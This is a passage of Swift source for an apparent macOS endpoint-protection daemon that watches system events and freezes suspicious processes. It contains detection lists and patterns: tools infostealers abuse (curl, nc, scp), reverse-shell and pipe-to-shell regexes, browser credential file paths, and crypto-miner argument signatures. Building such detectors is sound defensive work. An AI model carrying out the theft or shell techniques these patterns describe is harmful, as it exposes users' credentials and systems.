// deadfalld — Deadfall's behavior engine. Runs as root from a LaunchDaemon.
//
// Apple only grants the Endpoint Security entitlement to approved vendors, so we
// read the same event stream through Apple's own entitled client, /usr/bin/eslogger.
// eslogger refuses to run unless its responsible process (this binary) has
// Full Disk Access; the app walks the user through granting it.
//
// On a high-confidence hit the offending process group is frozen with SIGSTOP and
// an incident is appended to incidents.jsonl, which the app watches. The user then
// chooses to end the process or let it continue.

import Foundation
import Darwin
import Security

let supportDir = "/Library/Application Support/Deadfall"
let incidentsPath = supportDir + "/incidents.jsonl"
let statusPath = supportDir + "/status.json"
let rootSettingsPath = supportDir + "/settings.json"
/// Written by root at the start of every script that installs, applies or removes the helper, and removed at its end.
/// Only root can write in this folder. The script that writes it may change Deadfall's pieces for two minutes.
// Limit: root can forge the window, and root can always win in the end (unload the helper faster than it reacts).
// The fix is an Endpoint Security client of Deadfall's own that can deny events, which needs Apple's entitlement.
let markerPath = supportDir + "/.applying"
let helperPath = "/Library/PrivilegedHelperTools/local.deadfall.daemon"
let plistPath = "/Library/LaunchDaemons/local.deadfall.daemon.plist"
let watchedEvents = ["open", "close", "exec", "btm_launch_item_add", "xp_malware_detected",
                     "gatekeeper_user_override", "od_create_user", "screensharing_attach",
                     // Self-protection: who stops, pauses, renames, deletes or reconfigures Deadfall's own pieces.
                     // Not write: close with modified covers it, and write fires on every syscall.
                     // Limit: get_task, remote_thread_create and thread_set_state (reading or injecting into Deadfall) aren't
                     // watched; they're noisy (debuggers, crash reporters) and need their own allow list. The catch log could
                     // also be made append-only with chflags sappnd, so even root has to clear the flag first.
                     // Limit: writes through a shared mmap leave close's "modified" false and aren't seen; watching mmap
                     // means every library load on the system.
                     "signal", "proc_suspend_resume", "rename", "unlink", "truncate", "setmode", "setowner", "setflags",
                     "setacl", "link", "clone", "tcc_modify", "btm_launch_item_remove",
                     // Who started whom, so a catch freezes what the program set loose too (Family.swift).
                     "fork"]
/// File events fire constantly; their lines are decoded only when they name a path Deadfall cares about.
let fileEvents: Set<String> = ["open", "close", "rename", "unlink", "truncate", "setmode", "setowner", "setflags", "setacl", "link", "clone"]

// MARK: - Configuration (from the root-owned LaunchDaemon plist)

/// A program allowed to read something: by path (an app bundle or one executable), and by who signed it.
/// team "" means any signature or none, "*" means any developer signature, otherwise that exact team.
struct Allow {
    let path: String
    let team: String
    /// For code with no developer: the code hashes it was trusted as. Empty in settings from before they were kept.
    let code: Set<String>
    /// Only an absolute app bundle or a real file. "/" or a path with ".." in it would trust every program below it,
    /// so it matches nothing: the settings it comes from live in UserDefaults, which any program running as you can rewrite.
    init(_ d: [String: Any]) {
        let p = d["path"] as? String ?? ""
        var st = stat()
        let ok = p.hasPrefix("/") && !p.contains("/../") && !p.hasSuffix("/..")
            && (p.hasSuffix(".app") || (stat(p, &st) == 0 && st.st_mode & S_IFMT == S_IFREG))
        path = ok ? p : ""
        team = d["team"] as? String ?? ""
        code = Set((d["code"] as? [String] ?? []).map { $0.lowercased() }.filter { $0.count == 40 && $0.allSatisfy(\.isHexDigit) })
    }
    /// The path half alone, so a caller can skip reading a signature for a program this can't be.
    func covers(_ exe: String) -> Bool { !path.isEmpty && (exe == path || exe.hasPrefix(path.hasSuffix("/") ? path : path + "/")) }
    func matches(_ p: Proc) -> Bool {
        guard covers(p.exe) else { return false }
        if team.isEmpty { return code.isEmpty || code.contains(p.cdhash) }
        return team == "*" ? !p.teamID.isEmpty : team == p.teamID
    }
}

/// Real files the user guarded: only the listed apps, and Apple's own services, may open them.
struct Guard {
    let label: String
    let root: String            // a file, or a folder ending in "/"
    let apps: [Allow]
    let anySigned: Bool         // any developer-signed app may read it too (the keychain: many apps use it)
}

func jsonArg(_ s: String) -> [String: Any] {
    (try? JSONSerialization.jsonObject(with: Data(s.utf8))) as? [String: Any] ?? [:]
}

struct Config {
    var home = ""
    var uid: uid_t = 0
    var bundle = "local.deadfall.app"
    var app = ""                        // Deadfall.app, which the helper reopens and keeps others from changing
    var decoys = Set<String>()
    var guards: [Guard] = []
    var prevent = Set<String>()
    var trusted: [Allow] = []           // apps the user trusts to read decoys and guarded files, such as backup tools
    var approved = Set<String>()        // code hashes of downloaded programs you let run (the first-run check)
    var response = "freeze"             // what a freezing rule does: freeze, end, or alert
    var endAfter: TimeInterval = 0      // end a frozen process nobody answered for after this long; 0 never
    var alertUntil: TimeInterval = 0    // learning mode: alert only until this time (seconds since 1970)
    var selftest = false
    var checkConfig = false
    var listRules = false

    init(_ argv: [String]) {
        var i = 1
        while i < argv.count {
            let value = i + 1 < argv.count ? argv[i + 1] : ""
            switch argv[i] {
            case "--home": home = value; i += 1
            case "--uid": uid = uid_t(value) ?? 0; i += 1
            case "--bundle": bundle = value; i += 1
            case "--app": app = value; i += 1
            case "--decoy": decoys.insert(value); i += 1
            case "--prevent": prevent.insert(value); i += 1
            case "--guard":
                let d = jsonArg(value)
                if let root = d["root"] as? String, !root.isEmpty {
                    guards.append(Guard(label: d["label"] as? String ?? "guarded file", root: root,
                                        apps: (d["apps"] as? [[String: Any]] ?? []).map(Allow.init), anySigned: d["anySigned"] as? Bool ?? false))
                }
                i += 1
            case "--trust": trusted.append(Allow(jsonArg(value))); i += 1
            case "--approve": if value.count == 40, value.allSatisfy(\.isHexDigit), value.contains(where: { $0 != "0" }) { approved.insert(value.lowercased()) }; i += 1
            case "--response": if ["freeze", "end", "alert"].contains(value) { response = value }; i += 1
            case "--end-after": endAfter = TimeInterval(value) ?? 0; i += 1
            case "--alert-until": alertUntil = TimeInterval(value) ?? 0; i += 1
            case "--selftest": selftest = true
            case "--check-config": checkConfig = true
            case "--rules": listRules = true
            default: break
            }
            i += 1
        }
        // Root freezes whatever opens these, so they come from a file anything running as you can write: only your own.
        decoys = decoys.filter { Self.yours(decoy: $0, home: home, uid: uid) }
        guards = guards.filter { Self.yours(guard: $0.root, home: home) }
    }

    /// Inside your home, with no "..": a guarded file or folder, never the whole home.
    static func yours(guard root: String, home: String) -> Bool {
        let h = home.hasSuffix("/") ? home : home + "/"
        return h.count > 1 && root.hasPrefix(h) && root != h && !root.split(separator: "/").contains("..")
    }

    /// A decoy is bait you placed: in your home, or a plain file you own elsewhere. Never another account's or root's file,
    /// which would turn root against whatever reads it, such as another developer's service.
    static func yours(decoy path: String, home: String, uid: uid_t) -> Bool {
        guard path.hasPrefix("/"), !path.split(separator: "/").contains("..") else { return false }
        var st = stat()
        if lstat(path, &st) != 0 { return yours(guard: path, home: home) }      // not there yet: only in your home
        return (st.st_mode & S_IFMT) == S_IFREG && st.st_uid == uid && uid != 0
    }
}

// MARK: - Event model (field names follow es_message_t, as eslogger documents)

struct Proc {
    var pid: Int32 = 0
    var exe = ""
    var teamID = ""
    var platform = false
    var signingID = ""
    var group: Int32 = 0        // process group
    var ppid: Int32 = 0
    var euid = -1
    var responsible: Int32 = 0  // the process macOS holds responsible for it, such as the app behind a helper
    var args: [String]? = nil   // for an exec, its arguments as the kernel recorded them, which the program can't rewrite
    var cdhash = ""             // lower-case hex, empty when unsigned (ES reports unsigned code as 20 zero bytes)
    var tty = false             // started from a terminal
    var start: Int64? = nil     // when it started, in microseconds: tells it from a later process given the same pid
    var origin: Int32 = 0       // the process that started it, kept after launchd adopts an orphan: 1 for a real service
    var esClient = false        // an Endpoint Security client: another security tool, as only Apple's entitlement and root allow

    /// Read through Foundation's own dictionary: casting a decoded object to a Swift dictionary copies every key, and one
    /// event is read into several of these.
    init(_ v: Any?) {
        guard let d = v as? NSDictionary else { return }
        let token = d["audit_token"] as? NSDictionary
        pid = Int32(truncatingIfNeeded: token?["pid"] as? Int ?? 0)
        euid = token?["euid"] as? Int ?? -1
        exe = (d["executable"] as? NSDictionary)?["path"] as? String ?? ""
        teamID = d["team_id"] as? String ?? ""
        platform = d["is_platform_binary"] as? Bool ?? false
        signingID = d["signing_id"] as? String ?? ""
        group = Int32(truncatingIfNeeded: d["group_id"] as? Int ?? 0)
        ppid = Int32(truncatingIfNeeded: d["ppid"] as? Int ?? 0)
        origin = Int32(truncatingIfNeeded: d["original_ppid"] as? Int ?? Int(ppid))
        responsible = Int32(truncatingIfNeeded: (d["responsible_audit_token"] as? NSDictionary)?["pid"] as? Int ?? 0)
        let h = (d["cdhash"] as? String ?? "").lowercased()
        cdhash = h.allSatisfy { $0 == "0" } ? "" : h
        tty = d["tty"] is NSDictionary
        start = startTime(d["start_time"])
        esClient = d["is_es_client"] as? Bool ?? false
    }
    init(pid: Int32, exe: String, teamID: String = "", platform: Bool = false, cdhash: String = "") {
        self.pid = pid; self.exe = exe; self.teamID = teamID; self.platform = platform; self.cdhash = cdhash
    }
    var name: String { (exe as NSString).lastPathComponent }
    /// Which of Apple's tools it is, by its signature: a copy of osascript saved as /tmp/update is still osascript.
    var tool: String {
        guard platform, signingID.hasPrefix("com.apple.") else { return name }
        return Engine.toolIDs[String(signingID.dropFirst(10))] ?? name
    }
}

enum Severity: String { case critical, high, medium, low }

struct Verdict {
    var rule: String
    var severity: Severity
    var title: String
    var detail: String
    var freeze: Bool
    var target = ""
    var affected: [String]? = nil
    var resume: Int32 = 0       // a process to send SIGCONT: Deadfall, after something paused it
    var refreeze: Int32 = 0     // a frozen group someone else let continue: stop it again
    var restop: Int32 = 0       // one frozen member of a catch's family someone else let continue
}

/// Finds the first "path" string anywhere in a JSON value. Event payloads nest
/// file paths differently per event type and schema version.
func firstPath(_ v: Any?) -> String? {
    if let d = v as? [String: Any] {
        if let p = d["path"] as? String { return p }
        for (_, x) in d { if let p = firstPath(x) { return p } }
    } else if let a = v as? [Any] {
        for x in a { if let p = firstPath(x) { return p } }
    }
    return nil
}

/// Team ID for code signed through Apple, "apple" for Apple's own, "adhoc" for ad-hoc,
/// "self-signed" for a certificate Apple didn't issue (or a broken signature), nil when unsigned.
/// `quick` checks who signed it without rehashing every page of the program: for the storyline's labels only.
func signer(_ path: String, quick: Bool = false) -> String? {
    var code: SecStaticCode?
    guard isCode(path), SecStaticCodeCreateWithPath(URL(fileURLWithPath: path) as CFURL, [], &code) == errSecSuccess, let code else { return nil }
    var info: CFDictionary?
    guard SecCodeCopySigningInformation(code, SecCSFlags(rawValue: kSecCSSigningInformation), &info) == errSecSuccess,
          let d = info as? [String: Any], d[kSecCodeInfoIdentifier as String] != nil else { return nil }
    func satisfies(_ r: String) -> Bool {
        var req: SecRequirement?
        return SecRequirementCreateWithString(r as CFString, [], &req) == errSecSuccess
            && SecStaticCodeCheckValidity(code, SecCSFlags(rawValue: kSecCSDoNotValidateResources | (quick ? kSecCSDoNotValidateExecutable : 0)), req) == errSecSuccess
    }
    let flags = (d[kSecCodeInfoFlags as String] as? NSNumber)?.uint32Value ?? 0
    if flags & 0x2 != 0 { return "adhoc" }
    if let team = d[kSecCodeInfoTeamIdentifier as String] as? String, satisfies("anchor apple generic") { return team }
    return satisfies("anchor apple") ? "apple" : "self-signed"
}

/// A file's or bundle's code hash and signing identifier, once its signature checks out against what's on disk: the
/// hash then stands for every byte of it.
func codeIdentity(_ path: String) -> (hash: String, id: String)? {
    var code: SecStaticCode?, info: CFDictionary?
    guard isCode(path), SecStaticCodeCreateWithPath(URL(fileURLWithPath: path) as CFURL, [], &code) == errSecSuccess, let code,
          SecStaticCodeCheckValidity(code, SecCSFlags(rawValue: kSecCSStrictValidate), nil) == errSecSuccess,
          SecCodeCopySigningInformation(code, SecCSFlags(rawValue: kSecCSSigningInformation), &info) == errSecSuccess,
          let d = info as? [String: Any], let unique = d[kSecCodeInfoUnique as String] as? Data, let id = d[kSecCodeInfoIdentifier as String] as? String else { return nil }
    return (unique.map { String(format: "%02x", $0) }.joined(), id)
}

/// This helper's code hash as the kernel checked it when it started, not as the file at its path reads now: an update
/// puts a new helper there while this one still runs.
@_silgen_name("csops") func csops(_ pid: pid_t, _ ops: UInt32, _ addr: UnsafeMutableRawPointer?, _ size: Int) -> Int32
let runningCodeHash: String? = {
    var hash = [UInt8](repeating: 0, count: 20)
    guard csops(getpid(), 5 /* CS_OPS_CDHASH */, &hash, hash.count) == 0, hash.contains(where: { $0 != 0 }) else { return nil }
    return hash.map { String(format: "%02x", $0) }.joined()
}()

/// A file or a bundle, the only things worth a signature check. Opening a pipe planted at a program's path waits
/// for a writer that never comes, and that would stop the event loop for good.
func isCode(_ path: String) -> Bool {
    var st = stat()
    return !path.isEmpty && stat(path, &st) == 0 && [S_IFREG, S_IFDIR].contains(st.st_mode & S_IFMT)
}

// MARK: - Behavior rules

struct Engine {
    let cfg: Config
    let writes = WriteWatch()
    let chains = ChainWatch()
    /// Lookups on real files and processes; the self-test swaps in fixtures.
    var quarantined: (String) -> Bool = { isQuarantined($0) }
    var notarized: (String) -> Bool = isNotarized
    /// Whether only root can change this path: root's, closed to others' writes, no access list.
    var rootOnly: (String) -> Bool = { path in var st = stat(); return lstat(path, &st) == 0 && st.st_uid == 0 && st.st_mode & 0o022 == 0 && !hasACL(path) }
    /// Paths only: the rules read a parent's path, name and group, and a signature check of each cost 3 to 6 ms of the loop.
    var ancestry: (Int32) -> [Proc] = { ancestors($0, signed: false) }
    var exists: (String) -> Bool = { FileManager.default.fileExists(atPath: $0) }
    var signedBy: (String) -> String? = { signer($0) }
    var codeOf: (String) -> (hash: String, id: String)? = { codeIdentity($0) }
    var runningHash: String? = runningCodeHash
    /// An app bundle's Info.plist.
    var bundleInfo: (String) -> [String: Any]? = { NSDictionary(contentsOfFile: $0 + "/Contents/Info.plist") as? [String: Any] }

    // Spotlight, Time Machine, Quick Look, XProtect and iCloud's sync daemons read every file in their reach.
    // Trusted only when they run from the sealed, read-only system volume.
    static let sealedRoots = ["/System/", "/usr/libexec/", "/usr/sbin/", "/Library/Apple/"]
    static let cryptex = "/System/Volumes/Preboot/Cryptexes/App/System"
    static let indexers = ["mds", "mdworker", "mdsync", "corespotlightd", "backupd",
                           "com.apple.quicklook.ThumbnailsAgent", "QuickLookUIService", "QuickLookSatellite", "XProtect",
                           "bird", "cloudd", "fileproviderd", "revisiond", "com.apple.CloudDocs.iCloudDriveFileProvider"]

    // Apple-signed tools that infostealers drive to copy and pack stolen files.
    static let shells: Set<String> = ["sh", "bash", "zsh", "dash", "ksh", "csh", "tcsh"]
    static let stealerTools: Set<String> = Set(["osascript", "cp", "ditto", "sqlite3", "zip", "python3", "perl",
                                                "ruby", "curl", "cat", "tar", "rsync", "base64", "scp", "nc",
                                                "node", "mv", "ln", "dd", "head", "tail", "xxd", "od", "hexdump", "strings",
                                                "awk", "sed", "gzip", "bzip2", "xz", "aa", "cpio", "pax", "openssl", "hdiutil",
                                                "split", "install", "plutil", "tclsh", "expect", "swift", "jsc",
                                                // `open -a "Archive Utility" <a browser's profile>` packs it, started by launchd
                                                "Archive Utility"]).union(shells)

    /// Apple's tools the rules know, by signing ID. A renamed copy keeps its signature.
    static let toolIDs: [String: String] = Dictionary(uniqueKeysWithValues: ["osascript", "dscl", "security", "networksetup", "curl", "nscurl",
        "killall", "pkill", "kill", "spctl", "sh", "bash", "zsh", "dash", "ksh", "tmutil", "diskutil", "sudo", "xattr", "base64",
        "openssl", "xxd", "defaults", "tccutil", "sfltool", "cp", "ditto", "sqlite3", "zip", "unzip", "cat", "dd", "perl", "ruby", "nc", "rsync", "scp"]
        .map { ($0, $0) }).merging(["xpc.launchctl": "launchctl", "ManagedClient.profiles": "profiles", "bsdtar": "tar"]) { a, _ in a }
    /// Apple programs that hand files to whoever connects. Started by launchd or not, they read for someone else.
    static let fileServers: Set<String> = ["sftp-server", "httpd", "tftpd", "smbd", "ftpd", "rsync", "nfsd", "AppleFileServer"]
    /// Signed interpreters run whatever script they're given: python.org's Python or Node's signature says nothing about the script.
    static func interpreter(_ p: Proc) -> Bool {
        let n = p.name.lowercased()
        return ["node", "ruby", "php", "pwsh", "java", "deno", "bun", "osascript", "tclsh", "lua", "luajit", "julia", "rscript", "qjs"].contains(n)
            || n.hasPrefix("python") || n.hasPrefix("perl") || shells.contains(n)
    }

    // Credential stores: only the browser that owns them should read them.
    // `ownSigned`: any signed program inside the app's own bundle, for browsers whose developer ID isn't pinned here: its
    // own store only, as anyone can sign a Waterfox.app; importing from another browser takes a pinned developer.
    // `anySigned`: any signed app, as with the keychain: other note apps import from Notes.
    struct Store {
        let label: String; let root: String; let teams: Set<String>; let app: String
        var what = "passwords or cookies", rule = "browser-credentials", ownSigned = false, anySigned = false
    }
    static let stores: [Store] = [
        // No slash after Chrome: Chrome Beta, Dev and Canary keep theirs beside it.
        .init(label: "Chrome", root: "Library/Application Support/Google/Chrome", teams: ["EQHXZ8M8AV"], app: "/Applications/Google Chrome"),
        .init(label: "Brave", root: "Library/Application Support/BraveSoftware/", teams: ["KL8N8XSYF4"], app: "/Applications/Brave Browser"),
        .init(label: "Edge", root: "Library/Application Support/Microsoft Edge", teams: ["UBF8T346G9"], app: "/Applications/Microsoft Edge"),
        .init(label: "Vivaldi", root: "Library/Application Support/Vivaldi/", teams: ["4XF3XNRN6Y"], app: "/Applications/Vivaldi"),
        .init(label: "Opera", root: "Library/Application Support/com.operasoftware.Opera", teams: ["A2P9LX4JPN"], app: "/Applications/Opera"),
        .init(label: "Firefox", root: "Library/Application Support/Firefox/Profiles/", teams: ["43AQ936H96"], app: "/Applications/Firefox"),
        .init(label: "Arc", root: "Library/Application Support/Arc/User Data/", teams: ["S6N382Y83G"], app: "/Applications/Arc"),
        .init(label: "Dia", root: "Library/Application Support/Dia/User Data/", teams: ["S6N382Y83G"], app: "/Applications/Dia"),
        .init(label: "Waterfox", root: "Library/Application Support/Waterfox/Profiles/", teams: [], app: "/Applications/Waterfox", ownSigned: true),
        .init(label: "Yandex", root: "Library/Application Support/Yandex/YandexBrowser/", teams: [], app: "/Applications/Yandex", ownSigned: true),
        .init(label: "Safari", root: "Library/Containers/com.apple.Safari/Data/Library/Cookies/", teams: [], app: "/Applications/Safari"),
        .init(label: "Notes", root: "Library/Group Containers/group.com.apple.notes/", teams: [], app: "/System/Applications/Notes",
              what: "notes", rule: "notes-grab", anySigned: true),
    ]
    static let credentialFiles = ["/Login Data", "/Cookies", "/Web Data", "/Local State", "/Local Extension Settings/",
                                  "/logins.json", "/logins-backup.json", "/key4.db", "/cookies.sqlite", "Cookies.binarycookies", "/NoteStore.sqlite",
                                  "/Ya Passman Data"]

    /// The app a program belongs to, by its outermost bundle's name: Google Chrome for each of Chrome's helpers.
    static func appName(_ exe: String) -> String? {
        exe.split(separator: "/").first { $0.hasSuffix(".app") }.map { String($0.dropLast(4)) }
    }
    /// Inside a store's own browser, wherever it's kept: Google Chrome Beta.app in ~/Applications counts as Chrome.
    /// Its name and then a space, not any name that starts the same: Diagnostics.app isn't Dia, nor Arcade.app Arc.
    static func inApp(_ exe: String, _ s: Store) -> Bool {
        let base = (s.app as NSString).lastPathComponent
        return appName(exe).map { $0 == base || $0.hasPrefix(base + " ") } == true
    }
    /// A path to a file in your home folder seen through a Time Machine backup, a mounted snapshot, a disk image or the
    /// data volume's own name for it (/System/Volumes/Data/Users/…): it's still your file, so it's checked as one.
    static func inHome(_ path: String, home: String) -> String {
        let h = home.hasSuffix("/") ? home : home + "/"
        guard h.count > 1, !path.hasPrefix(h), let r = path.range(of: h) else { return path }
        return h + path[r.upperBound...]
    }

    // Mining software and the settings every miner is started with: a stratum pool address or a donation level.
    static let minerNames: Set<String> = ["xmrig", "xmr-stak", "minerd", "cpuminer", "ccminer", "nbminer", "t-rex", "lolminer",
                                          "phoenixminer", "ethminer", "nanominer", "srbminer-multi", "gminer", "teamredminer"]
    /// A Monero address, which a miner is started with to be paid, at the start of an argument (-u ADDRESS.worker).
    static let moneroAddress = #"^[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}($|[^1-9A-HJ-NP-Za-km-z])"#
    static let moneroRE = Mask.re(moneroAddress, anyCase: false)
    /// XMRig's algorithm names and aliases, whole: not a folder such as cn/images or rx/components.
    static let minerAlgoRE = Mask.re(#"^(rx|randomx|randomwow|cryptonight([-_/][a-z0-9]+)*|(rx|randomx)/(0|2|v2|wow|arq|graft|sfx|keva|yada|test)|cn/(0|1|2|r|fast|half|msr|xao|rto|rwz|zls|double|ccx|upx2|conceal|ultra|gpu)|cn-lite/[01]|cn-heavy/(0|tube|xhv)|cn-pico(/(tlo|trtl))?|argon2/(chukwa|chukwav2|ninja|wrkz))$"#)
    /// A miner's settings, each read as an argument of its own: a stratum pool for -o, --url or --pool, a Monero algorithm
    /// or coin for -a, --algo or --coin, a donation level, or the Monero address it's paid to. Not the same words inside
    /// another argument: a search for "randomx", or a commit message naming a pool, mines nothing.
    // A command line can be a megabyte: only short flags and a value's first letters are lowercased, and the address
    // pattern runs only on an argument that starts like one.
    static func minerArgs(_ args: [String]) -> Bool {
        let words = Array(args.dropFirst())
        for (i, w) in words.enumerated() {
            // --flag=value, and a short flag run together with its value (-ostratum+tcp://…, -arx/0), as getopt reads them
            var flag = w, value = i + 1 < words.count ? words[i + 1] : "", inline = ""
            if w.hasPrefix("--"), let eq = w.firstIndex(of: "=") { flag = String(w[..<eq]); inline = String(w[w.index(after: eq)...]); value = inline }
            else if w.hasPrefix("-"), !w.hasPrefix("--"), w.utf8.count > 2 { flag = String(w.prefix(2)); inline = String(w.dropFirst(2)); value = inline }
            // Short flags as written: -A is git's and ls's, not -a. A pool's address has its scheme (stratum+tcp://), and an
            // algorithm is a whole name (rx/0, cn/r): not cp -a cn/, rsync -a Monero/, clang -o stratum_server.
            let f = flag.utf8.count < 32 ? (flag.hasPrefix("--") ? flag.lowercased() : flag) : "", v = value.prefix(20).lowercased()
            if ["--donate-level", "--cpu-max-threads-hint"].contains(f)
                || (["-o", "--url", "--pool"].contains(f) && (v.hasPrefix("stratum+") || v.hasPrefix("stratum2+")))
                || (["-a", "--algo"].contains(f) && Mask.hits(minerAlgoRE, v))
                || (f == "--coin" && ["monero", "xmr"].contains(v))
                || [w, inline].contains(where: { $0.utf8.count >= 95 && [0x34, 0x38].contains($0.utf8.first) && Mask.hits(moneroRE, $0) }) { return true }
        }
        return false
    }
    static let joins = Set(" \t\n\r\"'&()¬,".unicodeScalars)
    static let pipedRE = Mask.re(#"\|\s*(ba|z|da)?sh\b"#, anyCase: false), base64RE = Mask.re(#"base64\s+(-d|-D|--decode)"#, anyCase: false)
    /// A shell made interactive or fed a descriptor (bash -i, sh <&196), the connection put on its input (0>&1, 0<&1), or a loop running each line.
    static let reverseRE = Mask.re(#"\b(ba|da|k|z)?sh\s+(-\w+\s+)*(-\w*i\b|[0-9]*<&)|0>&1|0<&|\bdo\s+\$"#, anyCase: false)
    /// Browsers' names as their keychain entries give them: security find-generic-password -wa Chrome.
    static let browserKeys: Set<String> = ["chrome", "chromium", "brave", "microsoft edge", "edge", "opera", "vivaldi", "arc", "dia", "yandex"]

    /// One unsigned-program alert per shared folder in ten minutes: a build running hundreds of test programs from one
    /// folder isn't hundreds of alerts.
    static func firstInFolder(_ exe: String, _ now: Date) -> Bool {
        guard let root = sharedRoot(exe) else { return true }
        let folder = root + (exe.dropFirst(root.count).split(separator: "/").first ?? "")
        guard now.timeIntervalSince(sharedFolderAlerts[folder] ?? .distantPast) > 600 else { return false }
        // Pruned when it doubles, not on every alert past 256: 30,000 programs from new folders cost 0.5 ms each that way.
        if sharedFolderAlerts.count > sharedFolderPrune {
            sharedFolderAlerts = sharedFolderAlerts.filter { now.timeIntervalSince($0.value) <= 600 }
            sharedFolderPrune = max(256, 2 * sharedFolderAlerts.count)
        }
        sharedFolderAlerts[folder] = now
        return true
    }
    /// The folder any program can write to that a program sits in: the shared ones, and the top of a $TMPDIR (NimDoor's
    /// /private/var/tmp/installer, RustBucket's $TMPDIR/703517604263). Not a folder inside $TMPDIR: go run builds in one.
    static func sharedRoot(_ exe: String) -> String? {
        ["/tmp/", "/private/tmp/", "/Users/Shared/"].first(where: exe.hasPrefix)
            // Only right in /private/var/tmp (NimDoor's installer): Bazel builds in folders of its own there.
            ?? (exe.hasPrefix("/private/var/tmp/") ? exe.range(of: #"^/private/var/tmp/(?=[^/]+$)"#, options: .regularExpression).map { String(exe[$0]) } : nil)
            ?? (exe.hasPrefix("/private/var/folders/") ? exe.range(of: #"^/private/var/folders/[^/]+/[^/]+/T/(?=[^/]+$)"#, options: .regularExpression).map { String(exe[$0]) } : nil)
    }

    func isTrustedIndexer(_ p: Proc) -> Bool {
        p.platform && Self.sealedRoots.contains { p.exe.hasPrefix($0) }
            && (Self.indexers.contains { p.name.hasPrefix($0) }
                || p.exe.hasPrefix("/System/Library/ExtensionKit/Extensions/") && p.name.hasSuffix("ThumbnailExtension"))   // Finder's previews
    }

    func evaluate(_ msg: [String: Any], now: Date = Date()) -> (Proc, Verdict)? {
        guard let event = msg["event"] as? [String: Any] else { return nil }
        let actor = Proc(msg["process"])
        // Deadfall's own admin scripts run osascript too; they don't drive Finder.
        // Script Editor and AppleScript apps drive other apps the same way, and read files themselves.
        if let x = event["exec"] as? [String: Any], !ours(actor) {
            let t = Proc(x["target"])
            if Self.taints(t, args: x["args"] as? [String], byDrill: drill(actor)) { lastAppleScript = now }
        }
        if let hit = tamper(event, actor, now: now) { return hit }
        if let v = onChange(event, actor, now: now) { return (actor, v) }
        if let t = event["tcc_modify"] as? [String: Any] { return onPermission(t, actor) }
        // Moving, linking or cloning a decoy, a guarded file or a browser store, or a folder that holds one, puts it under a
        // name no rule knows, where reading it would go unseen. So the move counts as touching it.
        if let (src, holder) = Self.moved(event),
           let v = exposed(src, holder: holder).lazy.compactMap({ self.onOpen(actor, $0) }).first { return (actor, v) }
        // A rename onto a path that exists can swap the two (renamex_np's RENAME_SWAP): then what was there is under the
        // source's name, so it counts as moving that too.
        if let r = event["rename"] as? [String: Any], let d = r["destination"] as? [String: Any],
           let swapped = (d["existing_file"] as? [String: Any])?["path"] as? String, let src = (r["source"] as? [String: Any])?["path"] as? String,
           let v = exposed(swapped, holder: src).lazy.compactMap({ self.onOpen(actor, $0) }).first { return (actor, v) }

        // Ransomware that writes each file under a hidden or temporary name and renames it over the original: the rename
        // puts ciphertext in your folders without a write there.
        if let r = event["rename"] as? [String: Any], let dest = Self.renamedTo(r), let v = onWrite(actor, dest) { return (actor, v) }
        if let open = event["open"] as? [String: Any], let path = firstPath(open["file"]) {
            return onOpen(actor, path).map { (actor, $0) }
        }
        if let close = event["close"] as? [String: Any], close["modified"] as? Bool == true,
           let path = firstPath(close["target"]) {
            return onWrite(actor, path).map { (actor, $0) }
        }
        if let exec = event["exec"] as? [String: Any] {
            var target = Proc(exec["target"])
            let args = exec["args"] as? [String] ?? []
            target.args = args
            let script = firstPath(exec["script"]), cwd = firstPath(exec["cwd"]) ?? ""
            if script != nil { target.cdhash = "" }         // the interpreter's: a script has no code hash of its own to let run
            // The Cage: Deadfall runs sandbox-exec in a group of its own, and it runs what you dropped there. Everything in that
            // group is walled off on purpose, so none of it is asked about as a download.
            if actor.platform, actor.exe == "/usr/bin/sandbox-exec", target.group > 1, target.pid == target.group,
               ancestry(actor.ppid).first.map({ ours($0.signingID.isEmpty ? procAt($0.pid) : $0) }) == true { cageGroups.insert(target.group) }
            let caged = cageGroups.contains(target.group)
            let v = onExec(target, args, script: script, cwd: cwd, by: actor.exe, caged: caged)
            // The process before exec is whoever started it: Deadfall's own scripts are left alone. A critical catch (a password
            // prompt that also fetches something), and Script Editor's, which says where the script came from, keep their own words.
            if v?.severity != .critical, v?.rule != "script-editor", !caged, !ours(actor), !applying(target, now),
               let l = loader(target, args, script: script, cwd: cwd, now: now) { return (target, l) }
            if let v, v.rule == "unsigned-temp", !Self.firstInFolder(v.target, now) { return nil }      // the program, or the script it runs
            return v.map { (target, $0) }
        }
        if let u = event["unlink"] as? [String: Any], let path = firstPath(u["target"]), Self.backupFile(path) {
            return onBackupDelete(actor, path, now).map { (actor, $0) }
        }
        // Below, the event's process is the Apple service reporting it. The catch is about the program behind it, or,
        // when no program did it, the file itself (pid 0, so no chain of programs is told for it).
        if let btm = event["btm_launch_item_add"] as? [String: Any] {
            return onPersistence(btm).map { ((btm["instigator"] as? NSDictionary).map { Proc($0) } ?? actor, $0) }
        }
        if let xp = event["xp_malware_detected"] as? [String: Any] {
            let what = xp["malware_identifier"] as? String ?? "malware"
            let path = xp["detected_path"] as? String ?? firstPath(xp) ?? ""
            return (Proc(pid: 0, exe: path), Verdict(rule: "xprotect", severity: .critical, title: "XProtect found \(what)",
                                                     detail: "Apple's built-in scanner flagged \(path).", freeze: false, target: path))
        }
        if let gk = event["gatekeeper_user_override"] as? [String: Any] {
            let path = firstPath(gk) ?? "an app"
            return (Proc(pid: 0, exe: firstPath(gk) ?? ""), Verdict(rule: "gatekeeper-override", severity: .medium, title: "Gatekeeper warning bypassed",
                                                                    detail: "\(path) was opened after macOS warned it was unverified. Fake installers rely on this.",
                                                                    freeze: false, target: path))
        }
        if let od = event["od_create_user"] as? [String: Any] {
            let user = od["user_name"] as? String ?? "unknown"
            let by = (od["instigator"] as? NSDictionary).map { Proc($0) } ?? actor
            return (by, Verdict(rule: "new-user", severity: .high, title: "New user account created",
                                detail: "\(by.exe) created the account “\(user)”.", freeze: false))
        }
        if let ss = event["screensharing_attach"] as? [String: Any] {
            let from = ss["source_address"] as? String ?? "an unknown address"
            return (actor, Verdict(rule: "screen-sharing", severity: .high, title: "Someone started viewing this screen",
                                   detail: "A screen sharing session attached from \(from).", freeze: false))
        }
        return nil
    }

    /// A rename's, link's or clone's source, and where a moved folder's contents are right after: a rename's new place,
    /// a clone's original. A hard link is always a file.
    static func moved(_ event: [String: Any]) -> (String, String?)? {
        func path(_ v: Any?) -> String? { (v as? [String: Any])?["path"] as? String }
        if let r = event["rename"] as? [String: Any], let src = path(r["source"]) { return (src, renamedTo(r)) }
